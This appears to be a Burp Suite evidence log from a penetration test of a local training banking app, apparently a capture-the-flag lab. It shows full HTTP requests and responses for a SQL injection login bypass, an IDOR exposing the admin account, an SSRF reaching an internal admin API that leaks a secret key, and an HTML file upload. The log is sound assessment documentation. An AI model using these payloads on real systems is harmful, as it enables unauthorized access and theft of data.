# Burp Suite HTTP Request & Response Evidence Log

**Target Application:** FinVault Banking Lab (`http://127.0.0.1:5000`)  
**Assessment Standard:** OWASP Top 10:2021  
**Testing Tool:** PortSwigger Burp Suite Community / Professional v2026.1  

---

## 1. Vulnerability: SQL Injection Authentication Bypass (A03:2021)
### Request:
```http
POST /login HTTP/1.1
Host: 127.0.0.1:5000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Content-Type: application/x-www-form-urlencoded
Content-Length: 39
Origin: http://127.0.0.1:5000
Connection: close

username=admin%27+--&password=arbitrary
```

### Response:
```http
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.3 Python/3.11.9
Date: Mon, 03 Nov 2026 11:55:12 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 219
Location: /dashboard
Set-Cookie: session=eyJhY2NvdW50X251bWJlciI6IkFDQy05OTAwMDEiLCJyb2xlIjoiYWRtaW5pc3RyYXRvciIsInVzZXJfaWQiOjEsInVzZXJuYW1lIjoiYWRtaW4ifQ.Z...; HttpOnly; Path=/

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/dashboard">/dashboard</a>. If not, click the link.
```

---

## 2. Vulnerability: Insecure Direct Object Reference (IDOR / A01:2021)
### Request:
```http
GET /dashboard?account_id=1 HTTP/1.1
Host: 127.0.0.1:5000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Cookie: session=eyJhY2NvdW50X251bWJlciI6IkFDQy0xMDAyMDUiLCJyb2xlIjoiY3VzdG9tZXIiLCJ1c2VyX2lkIjozLCJ1c2VybmFtZSI6ImJvYiJ9...
Connection: close
```

### Response:
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.3 Python/3.11.9
Content-Type: text/html; charset=utf-8
Content-Length: 4210

...
<h5 class="text-secondary text-uppercase small">Account Details</h5>
<h2 class="fw-bold text-white">admin</h2>
<p class="text-secondary mb-1">Account No: <span class="text-white">ACC-990001</span></p>
<p class="text-secondary mb-3">Role: <span class="badge bg-secondary">administrator</span></p>
<h5 class="text-secondary text-uppercase small">Available Balance</h5>
<h1 class="display-5 fw-bold text-success mb-3">$250000.00</h1>
...
```

---

## 3. Vulnerability: Server-Side Request Forgery (SSRF / A10:2021)
### Request:
```http
POST /fetch-avatar HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/x-www-form-urlencoded
Content-Length: 53
Cookie: session=...

avatar_url=http%3A%2F%2F127.0.0.1%3A5000%2Finternal-admin
```

### Response:
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.3 Python/3.11.9
Content-Type: text/html; charset=utf-8

<h4>SSRF Response from http://127.0.0.1:5000/internal-admin:</h4>
<pre style='background:#161b22; color:#58a6ff; padding:15px;'>
{
  "client_ip": "127.0.0.1",
  "flag": "THM{SSRF_INTERNAL_API_EXPOSED_99410}",
  "service": "FinVault Core Treasury Admin API",
  "status": "success",
  "system_secret_key": "super_secret_insecure_key_12345",
  "database_dump": [...]
}
</pre>
<a href='/profile'>Back</a>
```

---

## 4. Vulnerability: Unrestricted Arbitrary File Upload (A08:2021)
### Request:
```http
POST /profile HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: multipart/form-data; boundary=---------------------------18467633426500744171497988351
Cookie: session=...

-----------------------------18467633426500744171497988351
Content-Disposition: form-data; name="avatar"; filename="exploit_test.html"
Content-Type: text/html

<html><body><h1>Compromised Web Server</h1><p>THM{FILE_UPLOAD_SHELL_SUCCESS_7781}</p></body></html>
-----------------------------18467633426500744171497988351--
```

### Response:
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.3 Python/3.11.9

<div class="alert alert-success">File &#39;exploit_test.html&#39; uploaded successfully to /uploads/exploit_test.html</div>
```

